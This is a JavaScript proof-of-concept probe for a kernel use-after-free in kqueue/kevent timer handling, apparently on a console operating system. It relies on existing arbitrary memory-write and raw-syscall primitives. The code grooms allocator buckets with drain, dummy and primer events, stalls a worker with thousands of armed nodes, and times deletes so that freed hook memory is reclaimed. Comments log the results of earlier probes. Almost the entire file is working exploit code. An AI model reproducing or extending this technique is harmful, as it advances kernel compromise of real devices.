// probe542 — free-then-flush allocator test (last EVFILT reclaim shape).
// Delete the victims first, then free DUM=128 dummy hooks to evict them from any
// free quarantine into the alloc bucket, then add NP=192 primers.
// The 48-primer probes pop the 125-entry alloc-bucket stock and never reach the
// freed victim hooks. 256 adds drain the stock and reach the dumps.
// The earlier probes drained before the victims/settle, so the drain could run
// on a different CPU than the later frees. Here the order is
//   arm victims -> 800 us settle -> drain 250 -> delete+add -> after-hold poll.
// The drain, frees and adds then share the current CPU's zone bucket.
//
// probe531/533 polled during the hold. probe532 proved the victim tasks run
// only after the walk (count1=0 during, count2=48 after). So this version
// sleeps 3 ms after the delete/trigger (the walk finishes and the worker drains
// the stale tasks) and only then polls kqV.
//
// probe532 proved the -12 walk blocks the worker (count1=0, count2=48). So the
// probe531 zero was the allocator. Here, while the hold is active, allocate
// D=250 NON-FIRING far-future hooks to drain cache[1] to empty, then arm the 48
// past-due EV_DISABLE victims, settle, and run [48 deletes; 48 far-future
// primers]. The frees now dump into an empty alloc bucket and the primers pop
// the victim chunks. count>=1 is the allocator fix.
//
// probe530 measured ~226 us for 1024 -12 nodes (~220 ns/node).  This probe arms
// 8192 nodes in 128-entry rounds (each round's changelist lives in the stage,
// so no mmap/memcpy/slide is needed), then zeroes the watch page, waits for the
// head sentinel (walk start), and runs the -15 victim sequence while the global
// SceFastTaskq walk holds the worker:
//   arm 48 EV_DISABLE past-due victims -> settle 100 us -> one kevent
//   [48 deletes; 48 far-future primers] -> nonblocking poll kqV.
// count >= 1 proves the stale victim task survived the delete and the freed
// hook was reclaimed by a primer.  No write target, no reclaim carrier.
const SYS = {
  mmap: 477, open: 5, read: 3, write: 4, socketpair: 135, kqueue: 362, kevent: 363,
  nanosleep: 240,
};
const N12 = 0x2000;             // 8192 idents over the first half of one page
const CHUNK = 128;              // entries per arming round
const NCHUNK = N12 / CHUNK;     // 64
const KV = 48;
const NP = 192;
const DUM = 128;
const DRAIN = 250;
const P531_LOW = [0x10000000, 0x20000000, 0x30000000];
const P531_MAP_FIXED_EXCL = 0x5012;
const F12 = 0x0001fff4;         // EV_ADD | filter -12
const F15V = 0x0019fff1;        // EV_ADD|EV_ONESHOT|EV_DISABLE | -15
const F15D = 0x0002fff1;        // EV_DELETE | -15
const F15P = 0x0011fff1;        // EV_ADD|EV_ONESHOT | -15
let p531_headCh = 0, p531_bulkCh = 0, p531_vicCh = 0, p531_trigCh = 0, p542_dummyCh = 0;
let p533_kqZ = -1, p533_drainCh = 0, p531_ev = 0, p531_evbuf = 0, p531_ts = 0, p531_tsPast = 0, p531_tsFuture = 0, p531_tsZero = 0;
let p531_sleep = 0, p534_sleep3 = 0, p531_ff = 0, p531_sv = 0, p531_zp = 0, p531_np = 0;
let p531_P = -1, p531_zeroFd = -1, p531_svR = -1, p531_svW = -1;
let p531_kqS = -1, p531_kqP = -1, p531_kqV = -1;
let p531_fill0 = -2, p531_fill1 = -2, p531_armHead = -2, p531_zeroRet = -2;
let p531_blk = -2, p531_armVic = -2, p531_trig = -2, p531_count = -2;
let p531_armLast = -2, p531_id0 = -1;
function fill12(base, count, ident0) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, F12);
    write32(b + 0xc, 1);      // EQ
    write64(b + 0x10, 0n);
    write64(b + 0x18, 0n);
  }
}
function fillDrain() {
  for (let i = 0; i < DRAIN; i++) {
    const b = p533_drainCh + i * 0x20;
    write64(b, BigInt(0x2000 + i));
    write32(b + 8, F15P);
    write32(b + 0xc, 0);
    write64(b + 0x10, BigInt(p531_tsFuture));
    write64(b + 0x18, 0n);
  }
}
function fillVic() {
  for (let i = 0; i < KV; i++) {
    const b = p531_vicCh + i * 0x20;
    write64(b, BigInt(0x7000 + i));
    write32(b + 8, F15V);
    write32(b + 0xc, 0);
    write64(b + 0x10, BigInt(p531_tsPast));
    write64(b + 0x18, 0n);
  }
}
function fillTrig() {
  let o = 0;
  for (let i = 0; i < KV; i++, o++) {
    const b = p531_trigCh + o * 0x20;
    write64(b, BigInt(0x7000 + i));
    write32(b + 8, F15D); write32(b + 0xc, 0); write64(b + 0x10, 0n); write64(b + 0x18, 0n);
  }
  for (let i = 0; i < DUM; i++, o++) {
    const b = p531_trigCh + o * 0x20;
    write64(b, BigInt(0x2000 + i));
    write32(b + 8, F15D); write32(b + 0xc, 0); write64(b + 0x10, 0n); write64(b + 0x18, 0n);
  }
  for (let i = 0; i < NP; i++, o++) {
    const b = p531_trigCh + o * 0x20;
    write64(b, BigInt(0x9000 + i));
    write32(b + 8, F15P); write32(b + 0xc, 0); write64(b + 0x10, BigInt(p531_tsFuture)); write64(b + 0x18, 0n);
  }
}
function fillDummy() {
  for (let i = 0; i < DUM; i++) {
    const b = p542_dummyCh + i * 0x20;
    write64(b, BigInt(0x2000 + i));
    write32(b + 8, F15P); write32(b + 0xc, 0); write64(b + 0x10, BigInt(p531_tsFuture)); write64(b + 0x18, 0n);
  }
}
function poc_prepare() {
  p531_headCh = malloc(0x20);
  p531_bulkCh = malloc(CHUNK * 0x20);
  p533_drainCh = malloc(DRAIN * 0x20);
  p542_dummyCh = malloc(DUM * 0x20);
  p531_vicCh = malloc(KV * 0x20);
  p531_trigCh = malloc((KV + DUM + NP) * 0x20);
  p531_ev = malloc(0x40); p531_evbuf = malloc(NP * 0x20);
  p531_ts = malloc(16); write64(p531_ts, 2n); write64(p531_ts + 8, 0n);
  p531_tsPast = malloc(16); write64(p531_tsPast, 0xffffffffffffffffn); write64(p531_tsPast + 8, 0n);
  p531_tsFuture = malloc(16); write64(p531_tsFuture, 99n); write64(p531_tsFuture + 8, 0n);
  p531_tsZero = malloc(16); write64(p531_tsZero, 0n); write64(p531_tsZero + 8, 0n);
  p531_sleep = malloc(16); write64(p531_sleep, 0n); write64(p531_sleep + 8, 800000n); // 800 us: let the timer wheel go idle
  p534_sleep3 = malloc(16); write64(p534_sleep3, 0n); write64(p534_sleep3 + 8, 3000000n);
  p531_ff = malloc(0x1000); for (let i = 0; i < 0x1000; i++) write8(p531_ff + i, 0xff);
  p531_sv = malloc(8);
  const z = '/dev/zero'; p531_zp = malloc(z.length + 1);
  for (let i = 0; i < z.length; i++) write8(p531_zp + i, z.charCodeAt(i));
  write8(p531_zp + z.length, 0);
  const n = '/dev/null'; p531_np = malloc(n.length + 1);
  for (let i = 0; i < n.length; i++) write8(p531_np + i, n.charCodeAt(i));
  write8(p531_np + n.length, 0);
  globalThis.POC_ROUNDS = 67;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  const call = (rax, args, tag) => ({ rax, address: t.syscall_wrapper, args, tag });
  if (R === 0) return [
    call(SYS.mmap, [P531_LOW[0], 0x4000, 3, P531_MAP_FIXED_EXCL, -1, 0], 'mapP0'),
    call(SYS.mmap, [P531_LOW[1], 0x4000, 3, P531_MAP_FIXED_EXCL, -1, 0], 'mapP1'),
    call(SYS.mmap, [P531_LOW[2], 0x4000, 3, P531_MAP_FIXED_EXCL, -1, 0], 'mapP2'),
    call(SYS.open, [p531_np, 0, 0], 'null'),   // consume fd 0
    call(SYS.open, [p531_zp, 0, 0], 'zero'),
    call(SYS.socketpair, [1, 1, 0, p531_sv], 'sp'),
    call(SYS.kqueue, [], 'kqS'),
    call(SYS.kqueue, [], 'kqP'),
    call(SYS.kqueue, [], 'kqV'),
    call(SYS.kqueue, [], 'kqZ'),
    ER,
  ];
  if (R === 1) {
    if (p531_P < 0) return [ER];
    fill12(p531_headCh, 1, p531_P);
    fill12(p531_bulkCh, CHUNK, p531_P);
    return [
      call(SYS.write, [p531_svW, p531_ff, 0x1000], 'fillW0'),
      call(SYS.read, [p531_svR, p531_P, 0x1000], 'fillR0'),
      call(SYS.write, [p531_svW, p531_ff, 0x1000], 'fillW1'),
      call(SYS.read, [p531_svR, p531_P + 0x1000, 0x1000], 'fillR1'),
      call(SYS.kevent, [p531_kqS, p531_headCh, 1, 0, 0, 0], 'armHead'),
      call(SYS.kevent, [p531_kqP, p531_bulkCh, CHUNK, 0, 0, 0], 'arm0'),
      ER,
    ];
  }
  if (R >= 2 && R <= NCHUNK) {
    const c = R - 1;
    fill12(p531_bulkCh, CHUNK, p531_P + c * CHUNK);
    return [
      call(SYS.kevent, [p531_kqP, p531_bulkCh, CHUNK, 0, 0, 0], 'arm' + c),
      ER,
    ];
  }
  if (R === NCHUNK + 1) {
    fillDummy(); fillVic(); fillTrig();
    return [
      call(SYS.read, [p531_zeroFd, p531_P, N12], 'zeroPage'),
      call(SYS.kevent, [p531_kqS, 0, 0, p531_ev, 1, p531_ts], 'headBlock'),
      call(SYS.kevent, [p531_kqV, p542_dummyCh, DUM, 0, 0, 0], 'armDum'),
      call(SYS.kevent, [p531_kqV, p531_vicCh, KV, 0, 0, 0], 'armVic'),
      call(SYS.nanosleep, [p531_sleep, 0], 'settle'),
      call(SYS.kevent, [p531_kqV, p531_trigCh, KV + DUM + NP, 0, 0, 0], 'trigger'),
      call(SYS.nanosleep, [p534_sleep3, 0], 'afterHold'),
      call(SYS.kevent, [p531_kqV, 0, 0, p531_evbuf, NP, p531_tsZero], 'count'),
      ER,
    ];
  }
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const u32 = (a) => { try { return read_uint32(read_memory(a, 4, 'r'), 0); } catch (e) { return -1; } };
  if (R === 0) {
    p531_P = -1;
    for (let i = 0; i < 3; i++) if (num(v[1 + i]) === P531_LOW[i]) { p531_P = P531_LOW[i]; break; }
    p531_zeroFd = num(v[5]);
    p531_svR = -1; p531_svW = -1;
    try { p531_svR = u32(p531_sv); p531_svW = u32(p531_sv + 4); } catch (e) {}
    p531_kqS = num(v[7]); p531_kqP = num(v[8]); p531_kqV = num(v[9]); p533_kqZ = num(v[10]);
    beacon('P542R', `P=${p531_P}|zero=${p531_zeroFd}|sp=${p531_svR},${p531_svW}|kq=${p531_kqS},${p531_kqP},${p531_kqV},${p533_kqZ}`);
    return false;
  }
  if (R === 1) {
    p531_fill0 = num(v[2]); p531_fill1 = num(v[4]);
    p531_armHead = num(v[5]); p531_armLast = num(v[6]);
    beacon('P531F', `fill=${p531_fill0},${p531_fill1}|head=${p531_armHead}|arm0=${p531_armLast}`);
    return false;
  }
  if (R >= 2 && R <= NCHUNK - 1) return false;
  if (R === NCHUNK) {
    p531_armLast = num(v[1]);
    beacon('P531B', `armLast=${p531_armLast}|chunks=${NCHUNK}`);
    return false;
  }
  if (R === NCHUNK + 1) {
    p531_zeroRet = num(v[1]); p531_blk = num(v[2]);
    p531_armVic = num(v[3]); p531_trig = num(v[5]); p531_count = num(v[7]);
    p531_id0 = u32(p531_evbuf);
    beacon('P542C', `zero=${p531_zeroRet}|blk=${p531_blk}|dum=${num(v[3])}|vic=${p531_armVic}|trig=${p531_trig}|count=${p531_count}|id0=0x${(p531_id0 >>> 0).toString(16)}`);
    return false;
  }
  beacon('P542', `P=${p531_P}|blk=${p531_blk}|vic=${p531_armVic}|trig=${p531_trig}|count=${p531_count}`);
  return false;
}
function poc_finish() {}
